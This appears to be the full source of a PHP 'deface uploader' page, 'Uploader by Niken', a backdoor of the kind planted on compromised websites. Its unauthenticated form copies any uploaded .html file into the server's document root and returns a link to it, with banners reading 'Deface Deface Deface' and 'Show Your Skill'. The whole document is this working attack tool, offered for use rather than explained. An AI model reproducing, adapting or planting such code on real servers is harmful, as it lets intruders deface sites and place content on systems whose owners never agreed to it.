<!doctype html>
<html lang="en">
  <head>
    
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, shrink-to-fit=no">
    <meta name="description" content="{ Akses Buat Mastah }">
    <meta name="theme-color" content="#000">
    
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.1.3/css/bootstrap.min.css" integrity="sha384-MCw98/SFnGE8fJT3GXwEOngsV7Zt27NXFoaoApmYm81iuXoPkFOJwJ8ERdknLPMO" crossorigin="S1XT33N">
    <link href="https://fonts.googleapis.com/css?family=Acme|Sriracha|Iceland" rel="stylesheet">
    <link rel="icon" href="https://i.ibb.co/c3CRRPG/20200324-114817.jpg" type="image/jpg">
    <link rel='stylesheet' href='https://cdnjs.cloudflare.com/ajax/libs/font-awesome/4.1.0/css/font-awesome.min.css'>
    <script src='http://cdnjs.cloudflare.com/ajax/libs/jquery/2.1.3/jquery.min.js'></script> 
		<script src='https://cdnjs.cloudflare.com/ajax/libs/twitter-bootstrap/3.2.0/js/bootstrap.min.js'></script>
		<script src='https://unpkg.com/sweetalert/dist/sweetalert.min.js'></script>
    <title>Uploader by Niken</title>
    <style>
    	body{background : black; background-image: url(https://i.ibb.co/p3Fq949/ad2feaf69f0f3001732f69440d41bb4d.jpg); no-repeat center center/cover;
    		 height: 90%;
    background-position: center;
    background-repeat: no-repeat;
    background-size: cover;
   font-family:"Righteous";color:#fff;}
    	#ico{width:200px;height:150px;}
    </style>
  </head>
  <body>
    <div class="container text-center">
    	<font face="iceland" Size="6" color="lime">Akses Buat Mastah</font><br><font face="iceland" Size="5" color="lime"><b>&lt;\&gt; Deface Deface Deface &lt;\&gt;</b></font><br><br><br>
    	<br><br>
    	<form method="post" enctype="multipart/form-data">
    		<div class="row">
    			<div class="col">
    				<input id="previews" placeholder="Pilih File" class="form-control bg-transparent text-white" readonly="readonly">
    			</div>
    			
    			<div class="col">
    				<div class="input-group">
    					<div class="custom-file">
    						<input type="file" name="randsx" class="custom-file-input bg-transparent" id="FileSel">
    						<label class="custom-file-label bg-transparent" for="previews"></label>
    					</div>
    				</div>
    			</div>
    		</div>
    		<button type="submit" name="upload" class="btn btn-secondary btn-block bg-transparent mt-3" id="load" data-loading-text="<i class='fa fa-refresh fa-spin'></i> Silahkan tunggu">Upload</button>
    	</form><hr>
      	
    	<?php
$server   = $_SERVER['DOCUMENT_ROOT'];
	$namaFile = $_FILES['randsx']['name'];
	$getcwd   = "$server/$namaFile";
	$typeExt  = pathinfo($namaFile, PATHINFO_EXTENSION);
if(isset($_POST['upload'])){
if($namaFile !== ''){
	if(is_writable($server)){
		if($typeExt === 'html'){
			if($namaFile !== 'index.html'){
				if(@copy($_FILES['randsx']['tmp_name'], $getcwd)){
					$akses = 'http://'.$_SERVER['HTTP_HOST'].'/';
					echo '<script>swal("Succes", "Show Your Skill", "success")</script>';
					echo '<a href="'.$akses.$namaFile.'" target="_blank">Click Here!</a>';
				}else{
					echo '<script>swal("Error", "I dont know", "error")</script>';
				}
			}else{
				echo '<script>swal("Error", "Jangan ngindex tolol!!!", "error")</script>';
			}
		}else{
			echo '<script>swal("Problem", "just can extension .html", "info")</script>';
			}
		}else{
			echo '<script>swal("Error", "Server not a Support", "error")</script>';
		}
	}else{
		echo '<script>swal("Idiot", "Choose Your File", "info")</script>';
	}
}
?>
<footer>
	<font color="white" size="5" face="iceland"></small>
</footer>
    </div>
		<script>
			document.getElementById('FileSel').onchange = function()
			{
				document.getElementById('previews').value = this.value;
			};
			
			$('.btn').on('click', function(){
				var $this = $(this);
				$this.button('loading');
			});
			
		</script>
  </body>
</html>